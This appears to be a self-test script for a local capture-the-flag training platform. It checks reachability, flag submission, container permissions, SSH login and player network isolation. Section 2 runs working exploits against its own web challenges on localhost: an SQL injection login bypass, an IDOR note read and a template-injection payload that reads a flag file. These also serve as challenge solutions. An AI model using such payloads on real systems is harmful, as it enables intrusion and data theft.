#!/bin/sh
set -e
cd "$(dirname "$0")/.."

[ -f .env ] || { echo "Missing .env — copy .env.example to .env first."; exit 1; }
. ./.env

fail() { echo "FAIL: $1"; exit 1; }
ok() { echo "OK: $1"; }

grepflag() { tr -d '\r\n' | grep -oE 'TCI\{[^}]+\}' | head -n1; }

echo "== 1. Reachability =="
curl -fsS --max-time 10 http://localhost:8080/ >/dev/null 2>&1 && ok "platform http://localhost:8080" || fail "platform not reachable"
curl -fsS --max-time 10 http://localhost:8001/ >/dev/null 2>&1 && ok "web01 http://localhost:8001" || fail "web01 not reachable"
curl -fsS --max-time 10 http://localhost:8002/ >/dev/null 2>&1 && ok "web02 http://localhost:8002" || fail "web02 not reachable"
curl -fsS --max-time 10 http://localhost:8003/ >/dev/null 2>&1 && ok "web03 http://localhost:8003" || fail "web03 not reachable"

echo "== 2. Web exploits =="

# web01: SQLi bypass
curl -fsS --max-time 10 -c /tmp/tci_w1.jar \
  --data-urlencode "username=' OR 1=1 -- " --data-urlencode "password=x" \
  http://localhost:8001/login -o /dev/null
FOUND=$(curl -fsS --max-time 10 -b /tmp/tci_w1.jar \
  http://localhost:8001/dashboard | grepflag)
[ -n "$FOUND" ] || fail "web01: no flag obtained"
[ "$FOUND" = "$FLAG_WEB01" ] || fail "web01: flag mismatch (got $FOUND)"
ok "web01 SQLi -> $FOUND"

# web02: IDOR
curl -fsS --max-time 10 -c /tmp/tci_w2.jar \
  --data-urlencode "username=alice" --data-urlencode "password=Password123!" \
  http://localhost:8002/login -o /dev/null
FOUND=$(curl -fsS --max-time 10 -b /tmp/tci_w2.jar \
  "http://localhost:8002/notes?user_id=2" | grepflag)
[ -n "$FOUND" ] || fail "web02: no flag obtained"
[ "$FOUND" = "$FLAG_WEB02" ] || fail "web02: flag mismatch (got $FOUND)"
ok "web02 IDOR -> $FOUND"

# web03: upload -> template injection
printf '%s' "{{ self.__init__.__globals__['__builtins__']['open']('/app/flag.txt').read() }}" > /tmp/tci_payload.txt
curl -fsS --max-time 10 -F "file=@/tmp/tci_payload.txt;filename=notes.txt" \
  http://localhost:8003/upload -o /dev/null
FOUND=$(curl -fsS --max-time 10 http://localhost:8003/report/notes.txt | grepflag)
[ -n "$FOUND" ] || fail "web03: no flag obtained"
[ "$FOUND" = "$FLAG_WEB03" ] || fail "web03: flag mismatch (got $FOUND)"
ok "web03 upload/SSTI -> $FOUND"

echo "== 3. Flag checker =="
submit() { curl -fsS --max-time 10 -H 'Content-Type: application/json' \
  -d "{\"challenge_id\":\"$1\",\"flag\":\"$2\"}" http://localhost:8080/api/submit; }

R=$(submit web01 "$FLAG_WEB01")
echo "$R" | grep -q '"result":"Correct"' || fail "correct flag rejected: $R"
ok "correct flag accepted"

R=$(submit web01 "TCI{definitely-wrong}")
echo "$R" | grep -q '"result":"Wrong"' || fail "wrong flag accepted: $R"
ok "wrong flag rejected"

R=$(submit web03 "TCI{does-not-exist}")
echo "$R" | grep -q '"result":"Wrong"' || fail "unknown challenge leak: $R"
ok "unknown/partial flags rejected without feedback"

echo "== 4. Linux containers (runtime flag + perms) =="
check_flag() {
  svc=$1; path=$2; expected=$3; owner=$4; perm=$5
  [ -n "$owner" ] || owner=root
  [ -n "$perm" ] || perm=600
  perms=$(docker compose exec -T "$svc" stat -c '%U:%G %a' "$path" 2>/dev/null)
  echo "$perms" | grep -q "^$owner:$owner $perm$" || fail "$svc: bad perms '$perms' (want $owner:$owner $perm)"
  val=$(docker compose exec -T "$svc" cat "$path" 2>/dev/null | tr -d '\r\n')
  [ "$val" = "$expected" ] || fail "$svc: flag mismatch (got '$val')"
  ok "$svc flag at $path ($owner:$owner $perm) matches .env"
}
check_flag linux01 /home/alice/flag.txt "$FLAG_LINUX01" alice 600
check_flag linux02 /root/flag.txt "$FLAG_LINUX02"
check_flag linux03 /root/flag.txt "$FLAG_LINUX03"

echo "== 5. Terminal SSH (key-based auto-login) =="
docker compose exec -T ctf-platform python - <<'EOF' >/tmp/tci_term.out 2>&1 || fail "platform SSH probe failed"
import paramiko
for host in ["linux01", "linux02", "linux03"]:
    c = paramiko.SSHClient()
    c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    c.connect(host, username="player", key_filename="/keys/ctf_id_ed25519",
              look_for_keys=False, allow_agent=False, timeout=10)
    _, out, _ = c.exec_command("id; hostname")
    print(host, out.read().decode().strip())
    c.close()
print("TERMINAL_OK")
EOF
grep -q "TERMINAL_OK" /tmp/tci_term.out || { cat /tmp/tci_term.out; fail "terminal auto-login failed"; }
grep "linux0" /tmp/tci_term.out
ok "terminal SSH auto-login to all Linux containers"

echo "== 6. Terminal isolation (player shell cannot reach other services) =="
for svc in linux01 linux02 linux03; do
  docker compose exec -T "$svc" su player -c \
    'wget -q -O- --timeout=3 http://ctf-platform:8080/ >/dev/null 2>&1' \
    && fail "$svc: player can reach the platform" || ok "$svc: player cannot reach the platform"
  docker compose exec -T "$svc" su player -c \
    'wget -q -O- --timeout=3 http://web01:8001/ >/dev/null 2>&1' \
    && fail "$svc: player can reach other challenges" || ok "$svc: player cannot reach other challenges"
done

echo
echo "ALL TESTS PASSED"
